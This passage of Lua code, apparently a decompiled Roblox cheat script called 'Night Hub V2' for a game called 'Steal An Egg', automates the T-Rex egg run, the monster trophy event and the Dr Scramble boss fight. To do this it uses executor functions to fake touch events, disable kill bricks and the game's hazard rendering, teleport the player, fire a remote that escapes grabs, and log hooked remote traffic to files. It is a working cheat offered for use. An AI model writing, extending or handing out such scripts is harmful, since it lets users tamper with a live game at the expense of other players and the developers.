	for _, v6 in v, v2, v3 do
		local ok, result = pcall(arg.IsExpired, v6, arg2, serverTimeNow)
		local flag = not ok
		local v7, v8, v9, v10, flag2

		if ok then
			flag2 = not result
		else
			flag2 = flag
		end

		if flag2 then
			table.insert(rows, v6)
			tbl17.Trex.Mark(arg, arg2, v6, arg3, serverTimeNow, tbl26)
		end
	end

	tbl17.Trex.Rows = rows
	return tbl26
end

tbl17.Trex.Lane = function(arg, arg2, arg3, arg4)
	if not arg2[arg3] and not arg2[arg4] then
		return arg4
	end

	local huge = math.huge
	local v = arg3
	for n4 = 1, arg.Lanes + 0 do
		if not arg2[n4] and math.abs(n4 - arg3) < huge then
			huge = math.abs(n4 - arg3)
			v = n4
		end
	end

	return v
end

tbl17.Trex.Travel = function(arg, arg2, arg3)
	if tbl17.Fast("Trex") then
		tbl17.Status("AutoTrexRun", arg3 .. " (nhanh)")
		if tbl17.Dash(arg, 20, arg2) then
			return true
		end
		return arg2()
	end

	local v = tbl17.Trex.Module()
	local v2 = v and v.ReadCourse(Workspace)

	if not v2 then
		return false
	end

	local now = os.clock()
	local n = math.max(tbl6.WalkSpeed() * 1.15, 32)
	local v3, v4 = v.Locate(v2, arg)
	local v5 = v.LaneAt(v2, v4)

	while tbl17.Want("AutoTrexRun") do
		if os.clock() - now < 50 then
			if arg2() then
				return true
			end
			local v6 = v2
			local v7 = v
			local v8 = now
			local v9 = n
			local v10 = v5
			local v11 = v3
			local v12 = v6
			local v13 = v7
			local v14 = tbl6.Root()

			if not v14 then
				return false
			end

			local v15 = v8
			local v16 = v9
			local v17 = v11
			local v18 = v10
			v = v13
			v2 = v12
			now = v15
			n = v16
			v3 = v17
			v5 = v18

			if not tbl6.Alive() then
				return false
			end

			local v19, v20 = v.Locate(v2, v14.Position)
			local n2 = v3 - v19
			local v21, v22, v23

			if math.abs(n2) <= 4 then
				v21 = v19
				v22 = v20
				v23 = n2
				if v.LaneAt(v2, v22) == v5 then
					return true
				end
			else
				v21 = v19
				v22 = v20
				v23 = n2
			end

			local v24 = tbl17.Trex.Lane(v2, tbl17.Trex.Blocked(v, v2, v21), v.LaneAt(v2, v22), v5)
			local laneOffset = v.LaneOffset
			local v25 = v.Point(v2, v21 + math.clamp(v23, -25, 25), laneOffset(v2, v24))
			local lanes = v2.Lanes
			tbl17.Status(
				"AutoTrexRun",
				string.format("%s · còn %d st · làn %d/%d", arg3, math.floor(math.abs(v23)), v24, lanes)
			)
			tbl7.Run(v25, n, { Budget = 0.35, Slack = 3 })
			continue
		end

		break
	end

	return arg2()
end

tbl17.Trex.Home = function(arg)
	local v = tbl17.Trex.Module()
	v = v and v.ReadCourse(Workspace)

	if v then
		tbl17.Trex.Travel(v.Origin.Position, function()
			return not tbl17.Trex.Mine()
		end, "Chạy trứng T-Rex về")
	end

	if tbl17.Trex.Mine() then
		if tbl17.Fast("Trex") then
			tbl17.DashHome(arg, "AutoTrexRun", "Trứng T-Rex")
			return
		end
		tbl17.Deliver(arg, "AutoTrexRun")
		return
	end

	local v2 = tbl17.Egg(arg)
	v2 = v2 and tbl17.EggAt(v2)
	local v3 = tbl6.Root()

	if v2 and v3 and (v2 - v3.Position).Magnitude > 150 then
		tbl17.Pulled("Trex", "Trứng T-Rex")
	end
end

tbl17.Trex.Run = function()
	local localPlayer = Players.LocalPlayer

	if tbl17.Prepare() then
		if #tbl17.Trex.Rows == 0 then
			local fetchedAt = tbl17.Trex.FetchedAt

			if os.clock() - fetchedAt > 5 then
				tbl17.Trex.FetchedAt = os.clock()
				local FetchHerd, v = tbl3.Invoke("RF/TrexRun/FetchHerd", 4)

				if FetchHerd then
					tbl17.Trex.Take(v, true)
				end
			end
		end

		local v = tbl17.Trex.Egg()

		if v then
			local v2 = localPlayer
			local v3 = v
			local num = tonumber(tbl17.Trex.Attr("CarrierUserId"))
			if num == v2.UserId then
				tbl17.Trex.Home(v3.Uid)
				return
			end
			local playerByUserId = num and Players:GetPlayerByUserId(num)

			if playerByUserId then
				tbl17.Chase(playerByUserId, 20, function()
					return tbl17.Want("AutoTrexRun") and tonumber(tbl17.Trex.Attr("CarrierUserId")) == num
				end, "AutoTrexRun")

				return
			end

			local v4 = tbl17.EggAt(v3)

			if not v4 then
				return
			end

			if
				not tbl17.Trex.Travel(v4, function()
					return tbl17.Trex.Attr("CarrierUserId") ~= nil
				end, "Tới trứng T-Rex")
			then
				return
			end

			if tbl17.Trex.Attr("CarrierUserId") ~= nil then
				return
			end

			tbl17.Status("AutoTrexRun", "Đang nhặt trứng T-Rex")
			if not tbl17.Grab(v3.Uid, 3) then
				return
			end

			tbl17.Trex.Home(v3.Uid)
			return
		end

		tbl17.Status("AutoTrexRun", "Chưa thấy trứng T-Rex")
		tbl17.Pause(3, "T-Rex: chưa thấy trứng")
		return
	end
end

tbl3.On("RE/TrexRun/Herd", function(arg)
	tbl17.Trex.Take(arg, true)
end)

tbl3.On("RE/TrexRun/Wave", function(arg)
	tbl17.Trex.Take(arg, false)
end)

tbl3.On("RE/TrexRun/Trampled", function(arg)
	if arg == Players.LocalPlayer.UserId then
		local trex = tbl17.Trex
		trex.Trampled = trex.Trampled + 1
		tbl2.Log("WARN", "T-Rex: bị giẫm lần " .. tbl17.Trex.Trampled)
		return
	end
end)

tbl17.Add("T-Rex", 78, "AutoTrexRun", function()
	return tbl17.Want("AutoTrexRun") and tbl17.Trex.Live() and tbl6.Alive()
end, tbl17.Trex.Run, true)

tbl17.Monster = { Claimed = {}, Tried = {} }

tbl17.Monster.Map = function()
	return Workspace:FindFirstChild("MonsterEventMap")
end

tbl17.Monster.Live = function()
	return tbl17.Admin("MonsterEvent") or tbl17.Monster.Map() ~= nil
end

tbl17.Monster.Next = function()
	local winParts = tbl17.Monster.Map()
	winParts = winParts and winParts:FindFirstChild("WinParts")

	if not winParts then
		return nil
	end

	if tbl2.Every("MonsterWinParts", 5) then
		local GetWinParts, v = tbl3.Invoke("RF/MonsterEvent/GetWinParts", 4)

		if GetWinParts then
			local v2 = v

			if type(v2) == "table" then
				tbl17.Monster.Claimed = v2
			end
		end
	end

	local v, v2, v3 = ipairs(winParts:GetChildren())

	for _, v6 in v, v2, v3 do
		local isBasePart = v6:IsA("BasePart")
		local flag, v7, v8, v9, v10

		if isBasePart then
			flag = tbl17.Monster.Claimed[v6.Name] ~= true
		else
			flag = isBasePart
		end

		local now = os.clock()
		local v11 = tbl17.Monster.Tried[v6.Name]
		local v12, n3, v13, v14, v15, v16

		if v11 then
			v12 = now
			n3 = v11
		else
			v12 = now

			n3 = 0
		end

		local flag2 = v12 > n3

		if flag then
			if flag2 then
				return v6
			end

			continue
		end
	end

	return nil
end

tbl17.Monster.Safe = function()
	for _, v in ipairs(CollectionService:GetTagged("MonsterEventKillBrick")) do
		if v:IsA("BasePart") and v.CanTouch then
			v.CanTouch = false
		end
	end
end

tbl17.Monster.Run = function()
	if tbl17.Prepare() then
		tbl17.Monster.Safe()

		if tbl17.Monster.Map() then
			local v = tbl17.Monster.Next()

			if v then
				tbl17.Status("AutoMonsterEvent", "Đang tới cúp " .. v.Name)

				if
					tbl7.GoTo(v.Position + Vector3.new(0, 3, 0), math.max(tbl6.WalkSpeed() * 1.2, 40), {
						Slack = 4,
						Budget = 40,
						Abort = function()
							return not tbl17.Want("AutoMonsterEvent")
						end,
					}) ~= "arrived"
				then
					return
				end

				local v2 = tbl6.Root()

				if not v2 then
					return
				end

				pcall(firetouchinterest, v2, v, 0)
				pcall(firetouchinterest, v2, v, 1)
				task.wait(1)
				local flag = tbl17.Monster.Claimed[v.Name] == true
				local tried = tbl17.Monster.Tried
				local name = v.Name
				local now = os.clock()
				local v3, v4, v5, v6, n

				if flag then
					v3 = flag
					v4 = tried
					v5 = name
					v6 = now
					n = 0
				else
					v3 = flag
					v4 = tried
					v5 = name
					v6 = now
					n = 30
				end

				v4[v5] = v6 + n
				local status = tbl17.Status
				local v7, str

				if v3 then
					local v8 = v
					v7 = status
					str = "Đã nhận cúp " .. v8.Name
				else
					local v8 = v
					v7 = status
					str = "Chưa nhận được cúp " .. v8.Name .. ", thử cái khác"
				end

				v7("AutoMonsterEvent", str)
				return
			end

			tbl17.Status("AutoMonsterEvent", "Đã nhận hết cúp, chờ lượt mới")
			tbl17.Pause(10, "Quái vật: đã nhận hết cúp")
			return
		end

		tbl17.Status("AutoMonsterEvent", "Đang vào map sự kiện quái vật")
		tbl3.Invoke("RF/MonsterEvent/RequestTeleport", 6)
		task.wait(2)
		return
	end
end

tbl3.On("RE/MonsterEvent/WinPartsUpdated", function(claimed, arg)
	if type(claimed) == "table" then
		tbl17.Monster.Claimed = claimed
	end

	if arg == nil then
		return
	end
	tbl2.Count("MonsterTrophies", tonumber(arg) or 1)
	tbl2.Log("NGON", "Quái vật: nhận cúp +" .. tostring(arg))
end)

tbl17.Add("Quái vật", 76, "AutoMonsterEvent", function()
	return tbl17.Want("AutoMonsterEvent") and tbl17.Monster.Live() and tbl6.Alive()
end, tbl17.Monster.Run, true)

tbl17.Recorder = { Done = {} }

tbl17.Recorder.Text = function(arg, arg2)
	if typeof(arg) == "Instance" then
		return arg:GetFullName()
	end

	if type(arg) ~= "table" then
		return tostring(arg)
	end

	if arg2 <= 0 then
		return "{...}"
	end
	local tbl26 = {}

	for k, v in pairs(arg) do
		table.insert(tbl26, tostring(k) .. "=" .. tbl17.Recorder.Text(v, arg2 - 1))
		if #tbl26 >= 30 then
			return "{" .. table.concat(tbl26, ", ") .. "}"
		end
	end

	return "{" .. table.concat(tbl26, ", ") .. "}"
end

tbl17.Recorder.Tree = function(arg, arg2, arg3)
	if #arg3 >= 600 then
		return
	end
	local v = tbl17.Spot(arg)
	local str

	if arg:IsA("ProximityPrompt") then
		str = " prompt=" .. arg.ObjectText .. "/" .. arg.ActionText
	else
		str = ""
	end

	local v2 = tbl17.Recorder.Text(arg:GetAttributes(), 1)
	local insert = table.insert
	local str2 = string.rep("  ", 5 - arg2)
	local name = arg.Name
	local className = arg.ClassName
	local v3 = v
	local v4, v5, v6, v7, v8, v9, str3

	if v3 then
		v4 = str
		v5 = v2
		v6 = insert
		v7 = str2
		v8 = name
		v9 = className
		str3 = " @" .. tostring(v3)
	else
		v4 = str
		v5 = v2
		v6 = insert
		v7 = str2
		v8 = name
		v9 = className
		str3 = ""
	end

	local v10, v11, v12, v13, v14, str4

	if v5 == "{}" then
		v10 = v6
		v11 = v7
		v12 = v8
		v13 = v9
		v14 = str3
		str4 = ""
	else
		local str5 = " " .. v5
		v10 = v6
		v11 = v7
		v12 = v8
		v13 = v9
		v14 = str3
		str4 = str5
	end

	v10(arg3, v11 .. v12 .. " [" .. v13 .. "]" .. v14 .. v4 .. str4)
	if arg2 <= 0 then
		return
	end

	for _, child in ipairs(arg:GetChildren()) do
		tbl17.Recorder.Tree(child, arg2 - 1, arg3)
	end
end

tbl17.Recorder.Hook = function(arg, arg2)
	return arg.OnClientEvent:Connect(function(...)
		if #arg2 >= 3000 then
			return
		end
		local name = arg.Name
		local text = tbl17.Recorder.Text
		local tbl26 = { ... }
		table.insert(arg2, os.date("%H:%M:%S ") .. name .. " " .. text(tbl26, 3))
	end)
end

tbl17.Recorder.Start = function(arg, arg2)
	if writefile then
		local tbl26 = {
			"Night Hub event record: " .. arg .. " " .. os.date("%Y-%m-%d %H:%M:%S"),
			"Workspace attributes:",
		}

		for k, v in pairs(Workspace:GetAttributes()) do
			table.insert(tbl26, "  " .. k .. " = " .. tbl17.Recorder.Text(v, 2))
		end

		table.insert(tbl26, "Player attributes: " .. tbl17.Recorder.Text(Players.LocalPlayer:GetAttributes(), 1))

		if arg2 then
			table.insert(tbl26, "Map:")
			tbl17.Recorder.Tree(arg2, 5, tbl26)
		end

		table.insert(tbl26, "Remotes:")
		local v = tbl3.Root()
		local tbl27 = {}
		local v2 = ipairs
		local v3, children

		if v then
			local v4 = v
			v3 = v2
			children = v4:GetChildren() or {}
		else
			v3 = v2
			children = {}
		end

		for _, child in v3(children) do
			if child:IsA("RemoteEvent") and string.find(child.Name, "/" .. arg .. "/", 1, true) then
				table.insert(tbl27, tbl17.Recorder.Hook(child, tbl26))
			end
		end

		pcall(makefolder, "Night Hub V2")
		pcall(makefolder, "Night Hub V2/Steal An Egg")
		local str = "Night Hub V2/Steal An Egg/EventRecord-" .. arg .. "-" .. os.time() .. ".txt"
		pcall(writefile, str, table.concat(tbl26, "\n"))
		tbl2.Log("INFO", "Đang ghi dữ liệu sự kiện " .. arg)

		task.delay(180, function()
			for _, v4 in ipairs(tbl27) do
				v4:Disconnect()
			end

			pcall(writefile, str, table.concat(tbl26, "\n"))
			tbl2.Log("OK", "Đã ghi xong dữ liệu sự kiện " .. arg)
		end)

		return
	end
end

tbl17.Recorder.Watch = function()
	for _, v3 in ipairs({
		{ Name = "TrexRun", Live = tbl17.Trex.Live },
		{ Name = "MonsterEvent", Live = tbl17.Monster.Live, Root = tbl17.Monster.Map },
	}) do
		local now = os.clock()
		local v4 = tbl17.Recorder.Done[v3.Name]
		local v5, n3, v6, v7, v8, v9

		if v4 then
			v5 = now
			n3 = v4
		else
			v5 = now

			n3 = -math.huge
		end

		if v5 - n3 > 1800 and v3.Live() == true then
			tbl17.Recorder.Done[v3.Name] = os.clock()
			local spawn = task.spawn
			local start = tbl17.Recorder.Start
			local name = v3.Name
			local root = v3.Root
			local v10, v11, v12, v13, v14, v15, v16, v17

			if root then
				v10 = spawn
				v11 = start
				v12 = name

				v13 = v3.Root()
			else
				v10 = spawn
				v11 = start
				v12 = name
				v13 = root
			end

			v10(v11, v12, v13)
		end
	end
end

tbl17.Chore("Event recorder", 3, function()
	return true
end, tbl17.Recorder.Watch)

tbl3.On("RE/ScrambleBoss/Hazard", function(arg)
	if type(arg) == "table" then
		tbl17.Mech.Hazards[arg.Id or #tbl17.Mech.Hazards + 1] = arg
		return
	end
end)

tbl17.Mech.InArena = function()
	return Players.LocalPlayer:GetAttribute("InScrambleArena") == true
end

tbl17.Mech.Alive = function()
	if not Workspace:FindFirstChild("ScrambleArenaPortal") then
		return false
	end

	if Workspace:GetAttribute("Event_ScrambleBoss") == false then
		return false
	end
	local scrambleArena = Workspace:FindFirstChild("ScrambleArena")
	local str

	if scrambleArena then
		local v = tostring
		local attribute = scrambleArena:GetAttribute("Phase")
		local v2, str2

		if attribute then
			v2 = v
			str2 = attribute
		else
			v2 = v
			str2 = ""
		end

		str = v2(str2) or ""
	else
		str = ""
	end

	if tbl17.Mech.Done[str] then
		return false
	end
	return tbl17.Admin("ScrambleBoss") or str ~= ""
end

tbl17.Mech.Pad = function(arg)
	if not arg then
		return nil
	end

	local hitbox = arg:FindFirstChild("Hitbox", true)

	if hitbox and hitbox:IsA("BasePart") then
		return hitbox
	end

	for _, descendant in ipairs(arg:GetDescendants()) do
		if descendant:IsA("TouchTransmitter") and descendant.Parent:IsA("BasePart") then
			return descendant.Parent
		end
	end

	return nil
end

tbl17.Mech.Touch = function(arg)
	local v = tbl6.Root()

	if v then
		if not firetouchinterest then
			return
		end

		firetouchinterest(v, arg, 0)
		task.wait(0.05)
		firetouchinterest(v, arg, 1)
		return
	end
end

tbl17.Mech.Weapon = function(arg)
	local flag = arg:GetAttribute("IsBat") == true

	if not flag then
		flag = tostring(arg:GetAttribute("GearName") or ""):lower():find("scrambler", 1, true) ~= nil
	end

	return flag
end

tbl17.Mech.Swing = function()
	local mech = tbl17.Mech
	local swungAt = mech.SwungAt
	if os.clock() - swungAt < 0.12 then
		return
	end
	mech.SwungAt = os.clock()
	local v = tbl17.Tool(mech.Weapon)

	if v then
		local v2 = v
		if not tbl17.Equip(v2) then
			return
		end

		pcall(v2.Activate, v2)
		return
	end
end

tbl17.Mech.StandAt = function(arg, arg2)
	local v = tbl6.Character()
	local v2 = tbl6.Root()

	if v then
		if not v2 then
			return
		end

		if (v2.Position - arg).Magnitude <= 3 then
			return
		end
		v:PivotTo(CFrame.lookAt(arg, Vector3.new(arg2.X, arg.Y, arg2.Z)))
		v2.AssemblyLinearVelocity = Vector3.zero
		return
	end
end

tbl17.Mech.Danger = function(arg, arg2)
	local ScrambleBossHazards = tbl4.Require("Shared.Util.ScrambleBossHazards")

	if type(ScrambleBossHazards) ~= "table" then
		return false
	end

	if type(ScrambleBossHazards.Contains) ~= "function" then
		return false
	end

	local v, v2, v3 = pairs(tbl17.Mech.Hazards)

	for k, v6 in v, v2, v3 do
		local num = tonumber(v6.At)
		local n3, v7, v8, v9, v10

		if num then
			n3 = num
		else
			n3 = 0
		end

		local n4 = arg2 - n3
		local num2 = tonumber(
			type(ScrambleBossHazards.ActiveSeconds) == "function"
				and select(2, pcall(ScrambleBossHazards.ActiveSeconds, v6))
		)
		local n5

		if num2 then
			n5 = num2
		else
			local num3 = tonumber(v6.Warn)
			local n6, v15, v16, v17, v18

			if num3 then
				n6 = num3
			else
				n6 = 0
			end

			local num4 = tonumber(v6.Duration)
			local n7, v19, v20, v21, v22

			if num4 then
				n7 = num4
			else
				n7 = 3
			end

			n5 = n6 + n7
		end

		if n4 > n5 + 1 then
			tbl17.Mech.Hazards[k] = nil
			continue
		end

		local ok, result = pcall(ScrambleBossHazards.Contains, v6, math.max(n4, 0), arg, false, 0)

		if ok and result then
			return true
		end
	end

	return false
end

tbl17.Mech.Shield = function(arg)
	local mech = tbl17.Mech

	if arg then
		if not getconnections then
			return
		end

		local v, v2, v3 = ipairs(getconnections(RunService.RenderStepped))

		for _, v6 in v, v2, v3 do
			local ok, result = pcall(debug.info, v6.Function, "s")

			if ok and tostring(result):find("HazardView", 1, true) and v6.Enabled ~= false then
				pcall(v6.Disable, v6)
				table.insert(mech.Muted, v6)
			end
		end

		return
	end

	tbl7.Unmute(mech.Muted)
	mech.Muted = {}
end

tbl17.Mech.Center = function(arg)
	local mech = arg:FindFirstChild("Mech")
	mech = mech and mech:FindFirstChild("Hitbox")

	if mech and mech:IsA("BasePart") then
		return mech.Position
	end

	local v, v2, v3 = ipairs(arg:GetChildren())

	for _, v6 in v, v2, v3 do
		local isModel = v6:IsA("Model")
		local flag, v7, v8, v9, v10

		if isModel then
			flag = v6.Name ~= "Ball"
		else
			flag = isModel
		end

		flag = flag and v6.Name ~= "LeaveTeleport" and v6.Name ~= "Structure" and v6:FindFirstChild("Hitbox")

		if flag then
			if flag:IsA("BasePart") then
				return flag.Position
			end

			continue
		end
	end

	return nil
end

tbl17.Mech.Circle = function(arg, arg2, arg3)
	local n = (tonumber(arg:GetAttribute("FloorY")) or arg2.Y) + 3
	local serverTimeNow = Workspace:GetServerTimeNow()
	local v = nil
	local huge = math.huge
	local n2 = 15
	local n3 = 1

	local n5 = -1 + n3
	local n6 = -1 + n3

	while true do
		local n7 = n6 / 16 * 3.1415926535897931 * 2
		local z = arg2.Z
		local vector = Vector3.new(arg2.X + math.cos(n7) * 18, n, z + math.sin(n7) * 18)
		local magnitude = (vector - arg3.Position).Magnitude
		local n8, v2, v3, v4, v5, v6

		if tbl17.Mech.Danger(vector, serverTimeNow) then
			local v7 = n2
			local v8 = n3

			local v10 = n5
			n8 = magnitude + 10000
			v2 = vector
			v3 = v10
			v4 = v7
			v5 = v8
		else
			local v7 = n5
			local v8 = n2
			local v9 = n3

			n8 = magnitude
			v2 = vector
			v3 = v7
			v4 = v8
			v5 = v9

			if tbl17.Mech.Danger(v2, serverTimeNow + 0.4) then
				n8 += 10000
			end
		end

		local v7

		if n8 < huge then
			local v8 = n8
			local v9 = v2
			v7 = v3
			n2 = v4
			n3 = v5

			v = v9
			huge = v8
		else
			v7 = v3
			n2 = v4
			n3 = v5
		end

		local v8 = v7

		if v7 + n3 <= n2 then
			n5 = v7 + n3
			n6 = v8 + n3
			continue
		end

		break
	end

	return v
end

tbl17.Mech.Ball = function(arg, arg2)
	local mech = tbl17.Mech
	local ball = arg:FindFirstChild("Ball")

	if not ball then
		return false
	end

	local v = tbl17.Spot(ball)

	if not v then
		return false
	end

	local n = (tonumber(arg:GetAttribute("FloorY")) or v.Y) + 3
	local vector = Vector3.new(arg2.Position.X - v.X, 0, arg2.Position.Z - v.Z)
	local unit

	if vector.Magnitude > 1 then
		unit = vector.Unit or Vector3.new(1, 0, 0)
	else
		unit = Vector3.new(1, 0, 0)
	end

	if arg:GetAttribute("BallStunned") == true then
		mech.Push = nil
		mech.StandAt(Vector3.new(v.X, n, v.Z) + unit * 10, v)
		mech.Swing()
		local status = tbl17.Status
		local v2 = tostring
		local attribute = arg:GetAttribute("CoreStage")
		local v3, v4, n2

		if attribute then
			v3 = status
			v4 = v2
			n2 = attribute
		else
			v3 = status
			v4 = v2
			n2 = 0
		end

		v3("AutoMech", "Đang phá lõi " .. v4(n2) .. "/3")
		return true
	end

	local attribute = arg:GetAttribute("BallCoil")
	local coils = arg:FindFirstChild("Coils")
	local flag = type(attribute) == "string" and coils and coils:FindFirstChild(attribute)
	flag = flag and flag:GetAttribute("Home")

	if
		not mech.Push
		and tostring(arg:GetAttribute("BallTarget")) == tostring(Players.LocalPlayer.UserId)
		and typeof(flag) == "Vector3"
	then
		local vector2 = Vector3.new(flag.X - v.X, 0, flag.Z - v.Z)

		if vector2.Magnitude > 1 then
			local n2 = vector2.Unit * 40
			mech.Push = { Goal = Vector3.new(flag.X, n, flag.Z) + n2, Until = os.clock() + 8 }
		end
	end

	if mech.Push then
		local vector2 = Vector3.new(mech.Push.Goal.X - arg2.Position.X, 0, mech.Push.Goal.Z - arg2.Position.Z)

		if vector2.Magnitude < 4 then
			mech.Push = nil
			arg2.AssemblyLinearVelocity = Vector3.new(0, arg2.AssemblyLinearVelocity.Y, 0)
		else
			local until_ = mech.Push.Until

			if os.clock() > until_ then
				mech.Push = nil
				arg2.AssemblyLinearVelocity = Vector3.new(0, arg2.AssemblyLinearVelocity.Y, 0)
				return true
			else
				local n2 = vector2.Unit * 225
				arg2.AssemblyLinearVelocity = Vector3.new(n2.X, arg2.AssemblyLinearVelocity.Y, n2.Z)
				tbl17.Status("AutoMech", "Đang dụ quả cầu vào cuộn điện")
			end
		end

		return true
	end

	if vector.Magnitude > 18 then
		mech.StandAt(Vector3.new(v.X, n, v.Z) + unit * 12, v)
	elseif vector.Magnitude < 6 then
		mech.StandAt(Vector3.new(v.X, n, v.Z) + unit * 12, v)
		tbl17.Status("AutoMech", "Pha quả cầu, chờ nó nhắm vào bạn")
		return true
	end

	tbl17.Status("AutoMech", "Pha quả cầu, chờ nó nhắm vào bạn")
	return true
end

tbl17.Mech.Human = function(arg, arg2)
	local scrambleHuman = arg:FindFirstChild("ScrambleHuman")

	if not scrambleHuman then
		return false
	end

	local humanoidRootPart = scrambleHuman:FindFirstChild("HumanoidRootPart")
		or scrambleHuman:FindFirstChildWhichIsA("BasePart")
	local v, v2, v3

	if humanoidRootPart then
		local position = humanoidRootPart.Position

		if position then
			v = humanoidRootPart
			v2 = position
		else
			v3 = tbl17.Spot(scrambleHuman)
			v = humanoidRootPart
			v2 = v3
		end
	else
		v3 = tbl17.Spot(scrambleHuman)
		v = humanoidRootPart
		v2 = v3
	end

	if not v2 then
		return false
	end

	local v4, vector

	if v then
		local n = v.AssemblyLinearVelocity * 0.15
		v4 = v2
		vector = n
	else
		v4 = v2
		vector = Vector3.zero
	end

	local n = v4 + Vector3.new(vector.X, 0, vector.Z)
	local vector2 = Vector3.new(arg2.Position.X - n.X, 0, arg2.Position.Z - n.Z)
	local vector3 = Vector3.new(n.X, arg2.Position.Y, n.Z)
	local v5, n2

	if vector2.Magnitude > 1 then
		v5 = vector3
		n2 = vector2.Unit * 5
	else
		v5 = vector3
		n2 = Vector3.zero
	end

	local n3 = v5 + n2
	local v6 = tbl6.Character()

	if not v6 then
		return false
	end

	v6:PivotTo(CFrame.lookAt(n3, Vector3.new(v4.X, n3.Y, v4.Z)))
	tbl17.Mech.Swing()
	local status = tbl17.Status
	local v7 = tostring
	local attribute = arg:GetAttribute("HumanHits")
	local v8, v9, n4

	if attribute then
		v8 = status
		v9 = v7
		n4 = attribute
	else
		v8 = status
		v9 = v7
		n4 = 0
	end

	v8("AutoMech", "Đang đuổi Dr Scramble " .. v9(n4) .. "/" .. tostring(arg:GetAttribute("HumanNeeded") or 3))
	return true
end

tbl17.Mech.Fight = function(D)
	local o, E, i = tbl17.Mech, tbl6.Root(), Players.LocalPlayer
	if not E then
		return
	end
	if tbl.MechShield and tbl2.Every("MechShield", 1) then
		o.Shield(true)
	end
	if i:GetAttribute("ScrambleGrabbed") or tostring(D:GetAttribute("GrabVictim")) == tostring(i.UserId) then
		if os.clock() - (o.BrokeAt or 0) >= 0.08 then
			o.BrokeAt = os.clock()
			tbl3.Fire("RE/ScrambleBoss/HazardHit", -2)
		end
		tbl17.Status("AutoMech", "B\225\187\139 t\195\179m, \196\145ang tho\195\161t ra")
		return
	end
	i = tostring(D:GetAttribute("Phase") or "")
	if i == "Ball" and o.Ball(D, E) then
		return
	end
	if i == "Human" and o.Human(D, E) then
		return
	end
	local S = o.Center(D)
	if not S then
		tbl17.Status("AutoMech", "Ch\225\187\157 boss xu\225\186\165t hi\225\187\135n (" .. i .. ")")
		return
	end
	local M = o.Circle(D, S, E)
	if M then
		o.StandAt(M, S)
	end
	o.Swing()
	tbl17.Status(
		"AutoMech",
		string.format(
			"\196\144\195\161nh boss %s \226\128\162 %s / %s",
			i,
			tbl4.Format(tonumber(D:GetAttribute("Health")) or 0),
			tbl4.Format(tonumber(D:GetAttribute("MaxHealth")) or 0)
		)
	)
end

tbl17.Mech.Enter = function()
	local mech = tbl17.Mech
	local v = mech.Pad(Workspace:FindFirstChild("ScrambleArenaPortal"))

	if v then
		if not tbl17.Prepare() then
			return
		end

		tbl7.Swap()
		tbl17.Status("AutoMech", "Đang tới cổng đấu trường")

		tbl7.GoTo(v.Position, nil, {
			Slack = 8,
			Budget = 60,
			Abort = function()
				local AutoMech = tbl17.Want("AutoMech")
				local flag = not AutoMech
				local v2

				if AutoMech then
					v2 = mech.InArena()
				else
					v2 = flag
				end

				return v2
			end,
		})

		mech.Touch(v)
		task.wait(0.5)

		if not mech.InArena() then
			tbl3.Invoke("RF/ScrambleBoss/EnterArena", 5)
		end

		local now = os.clock()

		while not mech.InArena() do
			if os.clock() - now < 5 then
				task.wait(0.1)
				continue
			end
			break
		end

		if mech.InArena() then
			tbl17.Status("AutoMech", "Đã vào đấu trường")
			return
		end
		tbl17.Status("AutoMech", "Chưa vào được đấu trường, thử lại sau")
		tbl17.Pause(15, "Dr Scramble: chưa vào được đấu trường")
		return
	end

	tbl17.Status("AutoMech", "Chưa thấy cổng đấu trường")
	tbl17.Pause(15, "Dr Scramble: chưa thấy cổng")
end

tbl17.Mech.Leave = function(arg)
	local v = tbl17.Mech.Pad(arg:FindFirstChild("LeaveTeleport"))
	local v2 = tbl6.Character()

	if v then
		if not v2 then
			return
		end

		v2:PivotTo(CFrame.new(v.Position + Vector3.new(0, 3, 0)))
		task.wait(0.2)
		tbl17.Mech.Touch(v)
		return
	end
end

tbl17.Mech.Run = function()
	local D = tbl17.Mech
	if not (D.InArena()) then
		D.Enter()
		return
	end
	tbl7.Swap()
	local S = os.clock()
	while true do
		local Y = tbl17.Want("AutoMech") and D.InArena() and tbl6.Alive()
		if not (Y and os.clock() - S < 55) then
			break
		end
		Y = Workspace:FindFirstChild("ScrambleArena")
		local S = Y and tostring(Y:GetAttribute("Phase") or "") or ""
		if Y and D.Done[S] then
			tbl17.Status(
				"AutoMech",
				"Boss \196\145\195\163 g\225\187\165c, r\225\187\157i \196\145\225\186\165u tr\198\176\225\187\157ng"
			)
			tbl17.Alert("Dr Scramble", "Boss \196\145\195\163 b\225\187\139 h\225\186\161")
			D.Leave(Y)
			task.wait(2)
			return
		end
		if Y then
			D.Fight(Y)
		end
		RunService.Heartbeat:Wait()
	end
end

tbl17.Add("Dr Scramble", 88, "AutoMech", function()
	return tbl17.Want("AutoMech") and tbl6.Alive() and (tbl17.Mech.InArena() or tbl17.Mech.Alive())
end, tbl17.Mech.Run, true)

tbl17.Protected = function(arg)
	return tbl17.Lab.Keep[arg] == true or tbl17.Sakura.Loaded == arg
end

tbl17.Lab.Mutated = function(arg)
	if arg.BaseMutation ~= nil and arg.BaseMutation ~= "Normal" then
		return true
	end

	return type(arg.Mutations) == "table" and next(arg.Mutations) ~= nil
end

tbl17.Lab.Pool = function(arg, arg2, arg3)
	if type(arg2) == "table" then
		if arg2.Placement ~= nil then
			return
		end

		local v = arg3[tostring(arg2.AssetCategory)]
		if not v then
			return
		end

		table.insert(v, { Uid = arg, Scale = tonumber(arg2.AssetScale) or 0, Mutated = tbl17.Lab.Mutated(arg2) })
		return
	end
end

tbl17.Lab.Plan = function(arg)
	local requirements

	if type(arg.Requirements) == "table" then
		requirements = arg.Requirements or {}
	else
		requirements = {}
	end

	local tbl26 = {}
	local tbl27 = {}
	local tbl28 = {}
	local tbl29 = {}
	local tbl30 = {}

	for _, requirement in ipairs(requirements) do
		tbl26[tostring(requirement)] = {}
	end

	local v = tbl26
	local v2 = tbl28
	local v3 = v
	local v4 = pairs
	local eggInventory = tbl5.Get().EggInventory or {}
	local v5 = v2
	local v6 = v3
	local v7 = v5

	for k, v8 in v4(eggInventory) do
		local v9 = v6
		local v10 = v7
		local v11 = v9
		tbl17.Lab.Pool(k, v8, v11)
		local v12 = v10
		v6 = v11
		v7 = v12
	end

	local v8 = v6
	local v9 = v8

	for _, v10 in pairs(v8) do
		table.sort(v10, function(arg2, arg3)
			if arg2.Mutated == arg3.Mutated then
				return arg2.Scale < arg3.Scale
			end
			return arg3.Mutated
		end)
	end

	local v10, v11, v12 = ipairs(requirements)

	for _, v15 in v10, v11, v12 do
		local v19 = nil

		for _, v24 in ipairs(v9[tostring(v15)]) do
			if not v19 and not v7[v24.Uid] then
				v19 = v24
